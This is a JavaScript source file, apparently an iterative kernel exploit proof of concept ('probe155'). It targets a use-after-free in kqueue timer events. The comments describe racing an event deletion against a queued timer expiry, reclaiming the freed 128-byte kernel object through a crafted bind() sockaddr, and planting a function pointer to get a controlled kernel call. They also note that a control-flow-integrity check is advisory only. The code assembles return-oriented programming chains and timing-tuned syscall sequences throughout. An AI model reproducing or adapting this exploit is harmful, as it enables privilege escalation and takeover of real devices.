// probe155 — staggered victim deadlines, so the burst/victim alignment no
// longer depends on the (bimodal) decoy-arm speed.
//
// probe153: arm 1434 us put the victim deadline 770 us *before* the burst;
// the task ran immediately.  probe148 only worked because its arm was 623 us.
//
// Here the six victims are armed with ts = 1200,1700,...,3700 us.  The sleep
// is anchored to the victim arm (tvV), so each delete fires ~100 us after its
// own group's deadline:
//     sleep 550 us  -> delete group 0 (deadline 1200; nanosleep adds ~+750 us
//                      of 1 ms-tick rounding, measured in probe154, so the
//                      wake lands ~100 us after the deadline)
//     step  500 us  -> delete group 1 (deadline 1700)  ... etc.
// Whatever the arm, one group's deadline lands inside or just after the decoy
// burst (whose end is always T0+3000 us).  Each delete is followed by the
// AF_INET 128-byte getsockaddr reclaim whose payload sets
//     chunk+0x58 = ta_func    = 0xffffffffdeadbeef
//     chunk+0x60 = ta_context = 0
//
// probe151: bind() works for AF_INET (STREAM/DGRAM returned 0) and is blocked
// for AF_UNIX (abstract -> EAFNOSUPPORT, path -> EACCES).  kern_bind's
// getsockaddr still does malloc(namelen)+copyin before the protocol sees the
// address, and namelen is ours: pass a 128-byte "sockaddr_in" with
// sa_len=128, sa_family=AF_INET, port=0, addr=0.  The generic family check
// reads byte 1 only and in_bind reads the first 8 bytes, so the 128-byte
// chunk is allocated and filled with our payload:
//     chunk+0x58 = ta_func    = 0xffffffffdeadbeef
//     chunk+0x60 = ta_context = 0
//
// probe148/149 confirmed the UAF: the queued -15 expiry task runs after
// EV_DELETE and reads ta_func/ta_context from the freed 128-byte hook.
// The worker's CFI check is advisory only (0x806f3964 -> log at 0x806f3a57
// -> jmp back -> call r14), so ta_func can be any address.
//
// Reclaim: bind() on an AF_UNIX SOCK_DGRAM socket.  kern_bind's getsockaddr
// does malloc(namelen)+copyin(namelen) *first*, i.e. the first 128-byte
// allocation after the delete, so it takes the freed hook (same thread, LIFO),
// and the payload bytes land at the offsets the task reads:
//      hook+0x58 = sockaddr+0x58 = ta_func
//      hook+0x60 = sockaddr+0x60 = ta_context
// unp_bind allocates its own persistent copy as well.  namelen = sizeof
// (struct sockaddr_un) = 106 -> 128-byte bucket.
//
// Payload: abstract AF_UNIX name (sun_path[0]=0), ta_func = 0xffffffffdeadbeef,
// ta_context = 0.  If the reclaim lands, the worker jumps to 0xffffffffdeadbeef
// and the console panics with that RIP — direct proof of a controlled call.
//
// The rest of the timing is probe148's confirmed configuration:
//   ts_i = 3000 - 2.39*i us decoys, victim ts=1800 us, 8 ticklers,
//   sleep 1.8 ms, six stepped delete+bind attempts, 100 ms, oracle GET.
const P155_NDEC = 768;
const P155_NVIC = 6;
const P155_NTICK = 8;
const P155_SLOPE_NS = 2390;
const P155_C_US = 3000;
const P155_VIC_US = 1200;
const P155_SLEEP1_US = 550;
const P155_STEP_US = 500;
const P155_SLEEP2_US = 100000;
const P155_SA_LEN = 128;
const P155_DEC_ID0 = 0x1000;
const P155_VIC_ID0 = 0x3000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const SOCKET = S(0x1bb10); // 97
  const BIND = S(0x1d210);   // 104
  const GETTIMEOFDAY = S(0x1d930);
  const THR_NEW = S(0x1d470);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const US = 1n << 64n;
  const frac_ns = (ns) => (BigInt(ns) * US) / 1000000000n;

  const tsVic = [];
  for (let j = 0; j < P155_NVIC; j++) {
    const tsj = m(16);
    write64(tsj + 0, 0);
    write64(tsj + 8, frac_ns((P155_VIC_US + 500 * j) * 1000));
    tsVic.push(tsj);
  }
  const tsZero = m(16);
  write64(tsZero + 0, 0);
  write64(tsZero + 8, 0);
  const tsSleep1 = m(16);
  write64(tsSleep1 + 0, 0);
  write64(tsSleep1 + 8, BigInt(P155_SLEEP1_US) * 1000n);
  const tsSleep2 = m(16);
  write64(tsSleep2 + 0, 0);
  write64(tsSleep2 + 8, BigInt(P155_SLEEP2_US) * 1000n);
  const tsStep = m(16);
  write64(tsStep + 0, 0);
  write64(tsStep + 8, BigInt(P155_STEP_US) * 1000n);

  const chAt = (cbase, i, ident, filter, flags, fflags, data, udata) => {
    const p = cbase + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };

  // decoy burst
  const decCh = m(P155_NDEC * 0x20);
  for (let i = 0; i < P155_NDEC; i++) {
    const ts = m(16);
    const ns = P155_C_US * 1000 - P155_SLOPE_NS * i;
    write64(ts + 0, 0);
    write64(ts + 8, frac_ns(ns));
    chAt(decCh, i, P155_DEC_ID0 + i, -15, 0x1 | 0x10, 0, ts, 0);
  }

  const vicCh = m(P155_NVIC * 0x20);
  for (let i = 0; i < P155_NVIC; i++)
    chAt(vicCh, i, P155_VIC_ID0 + i, -15, 0x1 | 0x10, 0, tsVic[i], 0);

  // one delete change per attempt
  const delCh = m(P155_NVIC * 0x20);
  for (let j = 0; j < P155_NVIC; j++)
    chAt(delCh, j, P155_VIC_ID0 + j, -15, 0x2, 0, 0, 0);

  // 128-byte AF_INET sockaddr: sa_len, AF_INET, port 0, addr 0, payload
  const saBuf = m(P155_NVIC * P155_SA_LEN);
  for (let j = 0; j < P155_NVIC; j++) {
    const sa = saBuf + j * P155_SA_LEN;
    write8(sa + 0, P155_SA_LEN);
    write8(sa + 1, 2); // AF_INET
    write16(sa + 2, 0); // port 0
    write32(sa + 4, 0); // 0.0.0.0
    write64(sa + 0x58, 0xffffffffdeadbeefn); // ta_func
    write64(sa + 0x60, 0); // ta_context
  }

  const evbuf = m(8 * 0x20);
  const tv0 = m(16);
  const tvD = m(16);
  const tvV = m(16);
  const tvW = m(16);
  const tvS = [];
  for (let j = 0; j < P155_NVIC; j++) tvS.push(m(16));

  const threads = [];
  for (let k = 0; k < P155_NTICK; k++) {
    const st = m(0x800);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const H = st + 0x400;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0);
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0);
    e(KEVENT);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x400);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    threads.push({ st, H, param });
  }
  const patchKdSlots = (addr) => {
    for (const th of threads) write64(th.H + 16 + 8, addr);
  };

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  // sockets first (fd allocation would otherwise perturb the sweep)
  const fdSlots = [];
  for (let j = 0; j < P155_NVIC; j++) {
    fdSlots.push(nextSlot());
    calls.push({ address: SOCKET, args: [2, 2, 0], tag: 'sock' + j });
  }

  const kdSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kqd' });
  const kSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });

  calls.push({ raw: [t.pop_rdi, tv0, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tv0' });
  calls.push({ raw: [t.pop_r8, 0, t.pop_r9, 0], tag: 'zero89' });

  // decoy burst
  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rdKd' });
  const decSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, decCh, t.pop_rdx, P155_NDEC, t.pop_rcx, 0, KEVENT, t.pop_rdi, decSlot, t.store_rax],
    tag: 'dec',
  });
  calls.push({ raw: [t.pop_rdi, tvD, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvD' });

  // victims right after the decoys (probe143 position)
  calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rdK' });
  const vicSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, vicCh, t.pop_rdx, P155_NVIC, t.pop_rcx, 0, KEVENT, t.pop_rdi, vicSlot, t.store_rax],
    tag: 'vic',
  });
  calls.push({ raw: [t.pop_rdi, tvV, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvV' });

  for (let k = 0; k < P155_NTICK; k++)
    calls.push({ address: THR_NEW, args: [threads[k].param, 0x68], tag: 'thr' + k });

  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsSleep1, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep1',
  });
  calls.push({ raw: [t.pop_rdi, tvW, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvW' });

  for (let j = 0; j < P155_NVIC; j++) {
    if (j > 0) {
      calls.push({
        raw: [t.pop_rax, 240, t.pop_rdi, tsStep, t.pop_rsi, 0, t.syscall_wrapper],
        tag: 'step' + j,
      });
    }
    // EV_DELETE victim j (single change, 32-byte changelist -> 64 bucket)
    const delSlot = nextSlot();
    calls.push({
      raw: [
        t.pop_rdi, kSlot, MOV_EDI,
        t.pop_rsi, delCh + j * 0x20,
        t.pop_rdx, 1,
        t.pop_rcx, 0,
        KEVENT,
        t.pop_rdi, delSlot, t.store_rax,
      ],
      tag: 'del' + j,
    });
    // bind(): getsockaddr malloc(P155_SA_LEN) + copyin takes the freed hook
    const bSlot = nextSlot();
    calls.push({
      raw: [
        t.pop_rdi, fdSlots[j], MOV_EDI,
        t.pop_rsi, saBuf + j * P155_SA_LEN,
        t.pop_rdx, P155_SA_LEN,
        BIND,
        t.pop_rdi, bSlot, t.store_rax,
      ],
      tag: 'bind' + j,
    });
    calls.push({ raw: [t.pop_rdi, tvS[j], t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvS' + j });
  }

  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsSleep2, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep2',
  });

  const getSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rdi, kSlot, MOV_EDI,
      t.pop_rsi, 0,
      t.pop_rdx, 0,
      t.pop_rcx, evbuf,
      t.pop_r8, 8,
      t.pop_r9, tsZero,
      KEVENT,
      t.pop_rdi, getSlot, t.store_rax,
    ],
    tag: 'get',
  });

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  patchKdSlots(kdSlot);

  const outputs = [
    { tag: 'ev', addr: evbuf, length: 64 },
    { tag: 'tv0', addr: tv0, length: 16 },
    { tag: 'tvD', addr: tvD, length: 16 },
    { tag: 'tvV', addr: tvV, length: 16 },
    { tag: 'tvW', addr: tvW, length: 16 },
  ];
  for (let j = 0; j < P155_NVIC; j++) outputs.push({ tag: 'tvS' + j, addr: tvS[j], length: 16 });
  globalThis.PROBE_OUTPUTS = outputs;
  return calls;
}
